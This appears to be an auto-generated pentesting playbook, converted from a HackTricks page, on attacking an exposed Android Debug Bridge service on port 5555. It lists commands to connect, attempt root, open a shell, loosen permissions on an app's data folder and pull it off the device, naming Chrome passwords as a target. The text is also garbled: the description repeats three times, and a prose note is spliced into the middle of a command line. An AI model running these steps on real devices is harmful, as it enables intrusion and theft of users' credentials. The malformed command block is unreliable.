# 5555 - Android Debug Bridge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6F21CF8BEB9BF44A`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/5555-android-debug-bridge.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/5555-android-debug-bridge.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

From the docs: Android Debug Bridge (adb) is a versatile command-line tool that lets you communicate with a device. The adb command facilitates a variety of device actions, such as installing and debugging apps, and it provides access to a Unix shell that you can use to run a variety of commands on a device. Default port: 5555.

## Concept

From the docs: Android Debug Bridge (adb) is a versatile command-line tool that lets you communicate with a device. The adb command facilitates a variety of device actions, such as installing and debugging apps, and it provides access to a Unix shell that you can use to run a variety of commands on a device. Default port: 5555.

## Objective

Reproduce the documented solution for 5555 - Android Debug Bridge and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic Information
- Connect
- Dump App data

## Phases

### analysis: Basic Information

From the docs: Android Debug Bridge (adb) is a versatile command-line tool that lets you communicate with a device. The adb command facilitates a variety of device actions, such as installing and debugging apps, and it provides access to a Unix shell that you can use to run a variety of commands on a device. Default port: 5555.

**Expected:** PORT     STATE SERVICE VERSION
5555/tcp open  adb     Android Debug Bridge device (name: msm8909; model: N3; device: msm8909)

### analysis: Connect

If find the ADB service running in a port of a device and you can connect to it, you can get a shell inside the system: For more ADB commands check the following page: {% content-ref url="../mobile-pentesting/android-app-pentesting/adb-commands.md" %} adb-commands.md {% endcontent-ref %}

```bash
adb connect {target_ip}
adb root # Try to escalate to root
adb shell
```

### exfiltration: Dump App data

In order to completely download the data of an application you can: You can use this trick to retrieve sensitive information like chrome passwords. For more info about this check the information a references provided here.

```bash
# From a root console
chmod 777 /data/data/com.package
cp -r /data/data/com.package /sdcard Note: Using ADB attacker cannot obtain data directly by using command " adb pull /data/data/com.package". He is compulsorily required to move data to Internal storage and then he can pull that data.
adb pull "/sdcard/com.package"
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/5555-android-debug-bridge.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/5555-android-debug-bridge.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
